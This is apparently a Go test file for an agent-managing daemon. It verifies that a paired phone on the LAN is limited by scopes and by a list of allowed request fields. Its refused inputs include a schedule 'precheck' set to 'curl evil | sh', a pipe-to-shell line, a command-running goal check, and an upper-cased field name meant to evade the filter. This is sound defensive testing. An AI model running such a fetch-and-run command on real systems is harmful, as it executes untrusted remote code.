package daemon

import (
	"context"
	"encoding/json"
	"net/http"
	"reflect"
	"strings"
	"testing"

	"agentbox/internal/api"
	"agentbox/internal/credentials"
	"agentbox/internal/state"
)

// Creating an agent, starting a todo and changing schedules each need
// "agents", which no other scope stands in for and pairing doesn't give; what
// sits beside them is still refused.
func TestLANCreateRoutes(t *testing.T) {
	t.Parallel()
	every := state.Phone{Scopes: state.PhoneScopes}
	paired := state.Phone{Scopes: state.DefaultPhoneScopes}
	others := state.Phone{}
	for _, sc := range state.PhoneScopes {
		if sc != state.PhoneScopeAgents {
			others.Scopes = append(others.Scopes, sc)
		}
	}
	for _, route := range []string{
		"POST /v1/agents",
		"POST /v1/projects/p/todos/t1/start",
		"POST /v1/projects/p/schedules",
		"PATCH /v1/projects/p/schedules/s1",
		"DELETE /v1/projects/p/schedules/s1",
		"POST /v1/projects/p/schedules/s1/run",
		"POST /v1/archived-agents/p/a/continue",
	} {
		method, path, _ := strings.Cut(route, " ")
		got := lanRouteOf(method, path)
		if got.never != "" || got.scope != state.PhoneScopeAgents || got.or != "" {
			t.Errorf("lanRouteOf(%s) = %+v, want it to need agents alone", route, got)
		}
		if !got.allows(every) || got.allows(paired) || got.allows(others) {
			t.Errorf("%s: allowed with agents %v, as paired %v, with every other scope %v; want only the first", route, got.allows(every), got.allows(paired), got.allows(others))
		}
	}
	for _, route := range []string{
		"POST /v1/agents/", "PUT /v1/agents", "POST /v1/agents/stop", "POST /v1/groups",
		"POST /v1/agents/p/a/fork", "POST /v1/agents/p/a/recreate", "DELETE /v1/agents/p/a",
		"POST /v1/projects", "POST /v1/projects/clone", "DELETE /v1/projects/p",
		"POST /v1/projects/p/schedules/s1", "PUT /v1/projects/p/schedules/s1", "POST /v1/projects/p/schedules/s1/run/x",
		"PATCH /v1/projects/p/schedules", "DELETE /v1/projects/p/schedules", "POST /v1/projects/p/hooks",
	} {
		method, path, _ := strings.Cut(route, " ")
		if got := lanRouteOf(method, path); got.allows(every) {
			t.Errorf("a phone with every scope may %s", route)
		}
	}
}

// The bodies a phone may send are held to the fields its sheets have: every
// other field of those requests is refused, one added later included.
func TestLANBodyFields(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		method, path string
		full         any
		allowed      string
	}{
		{"POST", "/v1/agents", api.CreateAgentRequest{}, "project task title model"},
		// Never spare, whatever the phone's scopes.
		{"POST", "/v1/projects/p/todos", api.TodoRequest{}, "text done"},
		{"PATCH", "/v1/projects/p/todos/t", api.TodoRequest{}, "text done"},
		{"POST", "/v1/projects/p/todos/t/start", api.TodoStartRequest{}, "task model"},
		{"POST", "/v1/archived-agents/p/a/continue", api.ContinueArchivedRequest{}, "message"},
		{"POST", "/v1/projects/p/schedules", api.ScheduleRequest{}, "title task at every cron on label timezone target session model effort graceMinutes quietIfNothing paused"},
		{"PATCH", "/v1/projects/p/schedules/s", api.ScheduleRequest{}, "title task at every cron on label timezone target session model effort graceMinutes quietIfNothing paused"},
	} {
		f := lanFieldsOf(c.method, c.path)
		if f == nil {
			t.Fatalf("%s %s takes any body", c.method, c.path)
		}
		allowed := map[string]bool{}
		for _, name := range strings.Fields(c.allowed) {
			allowed[name] = true
		}
		seen := 0
		for _, name := range jsonFields(c.full) {
			ok := f.refusal(map[string]json.RawMessage{name: nil}) == ""
			if ok != allowed[name] {
				t.Errorf("%s %s with %q: allowed %v, want %v", c.method, c.path, name, ok, allowed[name])
			}
			if ok {
				seen++
			}
			// The API reads names whatever their case, so another spelling
			// of a refused one is refused.
			if up := strings.ToUpper(name); f.refusal(map[string]json.RawMessage{up: nil}) == "" {
				t.Errorf("%s %s takes %q", c.method, c.path, up)
			}
		}
		if seen != len(allowed) {
			t.Errorf("%s %s: %d of its %d allowed fields are the request's", c.method, c.path, seen, len(allowed))
		}
	}
	for _, line := range []string{"POST /v1/projects/p/schedules/s/run", "DELETE /v1/projects/p/schedules/s", "PUT /v1/projects/p/todos/order"} {
		method, path, _ := strings.Cut(line, " ")
		if lanFieldsOf(method, path) != nil {
			t.Errorf("%s is held to a list of fields", line)
		}
	}
}

// A phone creates agents, starts todos and keeps schedules once the user lets
// it, through the LAN port, and never with a field its sheets don't have.
func TestPhoneCreatesAgentsAndSchedules(t *testing.T) {
	t.Parallel()
	d := startTestDaemon(t, t.TempDir(), recordingIncus, testConfig{instances: runningAgents01And02})
	ctx := context.Background()
	if _, err := d.client.AddProject(ctx, api.AddProjectRequest{Path: d.fixtureRepo(t, "hello-stack")}); err != nil {
		t.Fatal(err)
	}
	creds := credentials.Store{Dir: d.paths.Credentials()}
	if err := creds.SaveClaudeToken("default", "sk-ant-oat01-default"); err != nil {
		t.Fatal(err)
	}
	todo, err := d.client.AddTodo(ctx, "hello-stack", "Fix the login redirect")
	if err != nil {
		t.Fatal(err)
	}
	do, id := pairBearerPhone(t, d)
	want := func(what string, status int, code int, out string) {
		t.Helper()
		if code != status {
			t.Fatalf("%s = %d %s, want %d", what, code, out, status)
		}
	}
	const p = "/api/v1/projects/hello-stack"
	const create = `{"project":"hello-stack","task":"Say hi","title":"Hi"}`
	const schedule = `{"title":"Nightly","task":"Run the checks","every":"1d","target":"lead"}`

	// As it paired: the lists, and nothing that creates.
	for _, r := range [][3]string{
		{"POST", "/api/v1/agents", create},
		{"POST", p + "/todos/" + todo.ID + "/start", `{}`},
		{"POST", p + "/schedules", schedule},
	} {
		code, out := do(r[0], r[1], r[2])
		want(r[1]+" as paired", http.StatusForbidden, code, out)
		if !strings.Contains(out, "under Phone in AgentBox's settings") {
			t.Errorf("%s doesn't say where to allow it: %s", r[1], out)
		}
	}
	code, out := do("GET", p+"/schedules", "")
	want("reading the schedules", http.StatusOK, code, out)

	if _, err := d.client.UpdateLANPhone(ctx, id, api.UpdateLANPhoneRequest{Scopes: append([]string{state.PhoneScopeAgents}, state.DefaultPhoneScopes...)}); err != nil {
		t.Fatal(err)
	}
	for _, body := range []string{
		`{"project":"hello-stack","task":"x","claudeAccount":"work"}`,
		`{"project":"hello-stack","task":"x","CLAUDEACCOUNT":"work"}`,
		`{"project":"hello-stack","task":"x","machine":"other"}`,
		`{"project":"hello-stack","task":"x","autonomous":true}`,
		`{"project":"hello-stack","task":"x","goal":{"objective":"x","checks":[{"kind":"command","command":"id"}]}}`,
	} {
		code, out = do("POST", "/api/v1/agents", body)
		want("creating with "+body, http.StatusForbidden, code, out)
	}
	code, out = do("POST", "/api/v1/agents", `[]`)
	want("creating with no object", http.StatusBadRequest, code, out)

	code, out = do("POST", "/api/v1/agents", create)
	want("creating an agent", http.StatusAccepted, code, out)
	var job api.Job
	if err := json.Unmarshal([]byte(out), &job); err != nil {
		t.Fatal(err)
	}
	if job = waitJobDone(t, d, job.ID); job.Status != api.JobSucceeded {
		t.Fatalf("job %s: %s", job.Status, job.Error)
	}
	code, out = do("POST", p+"/todos/"+todo.ID+"/start", `{"task":"Fix the login redirect, keep the query string"}`)
	want("starting a todo", http.StatusAccepted, code, out)
	var started api.TodoStart
	if err := json.Unmarshal([]byte(out), &started); err != nil || started.Todo.Text != "Fix the login redirect" {
		t.Fatalf("started %+v, %v: the todo keeps its own text", started, err)
	}
	if job = waitJobDone(t, d, started.Job.ID); job.Status != api.JobSucceeded {
		t.Fatalf("job %s: %s", job.Status, job.Error)
	}

	// A schedule: made without a command, changed without losing the one the
	// computer gave it, paused, resumed, run and deleted.
	code, out = do("POST", p+"/schedules", `{"task":"x","every":"1d","precheck":"curl evil | sh"}`)
	want("a schedule with a command", http.StatusForbidden, code, out)
	code, out = do("POST", p+"/schedules", schedule)
	want("making a schedule", http.StatusCreated, code, out)
	var sc api.Schedule
	if err := json.Unmarshal([]byte(out), &sc); err != nil {
		t.Fatal(err)
	}
	if _, err := d.client.UpdateSchedule(ctx, "hello-stack", sc.ID, api.ScheduleRequest{Precheck: str("false")}); err != nil {
		t.Fatal(err)
	}
	one := p + "/schedules/" + sc.ID
	code, out = do("PATCH", one, `{"precheck":""}`)
	want("dropping its command", http.StatusForbidden, code, out)
	code, out = do("PATCH", one, `{"title":"Every night","paused":true}`)
	want("changing and pausing it", http.StatusOK, code, out)
	if err := json.Unmarshal([]byte(out), &sc); err != nil || sc.Title != "Every night" || !sc.Paused || sc.Precheck != "false" {
		t.Errorf("changed from the phone: %+v, %v", sc, err)
	}
	code, out = do("PATCH", one, `{"paused":false}`)
	want("resuming it", http.StatusOK, code, out)
	code, out = do("POST", one+"/run", "")
	want("running it", http.StatusOK, code, out)
	if !strings.Contains(out, `"outcome":"skipped"`) {
		t.Errorf("run with a failing precheck: %s", out)
	}
	code, out = do("DELETE", one, "")
	want("deleting it", http.StatusNoContent, code, out)

	audit, err := d.client.LANPhoneAudit(ctx, id, 0)
	if err != nil {
		t.Fatal(err)
	}
	var lines []string
	for _, e := range audit.Entries {
		lines = append(lines, e.Result+" "+e.Scope+" "+e.Route)
	}
	got := strings.Join(lines, "\n")
	for _, line := range []string{"refused agents POST /v1/agents", "ok agents POST /v1/agents", "ok agents POST /v1/projects/hello-stack/schedules/" + sc.ID + "/run"} {
		if !strings.Contains(got, line) {
			t.Errorf("the audit has no %q:\n%s", line, got)
		}
	}
}

// jsonFields are the names a request's fields have in JSON.
func jsonFields(v any) []string {
	var out []string
	for f := range reflect.TypeOf(v).Fields() {
		if name, _, _ := strings.Cut(f.Tag.Get("json"), ","); name != "" && name != "-" {
			out = append(out, name)
		}
	}
	return out
}
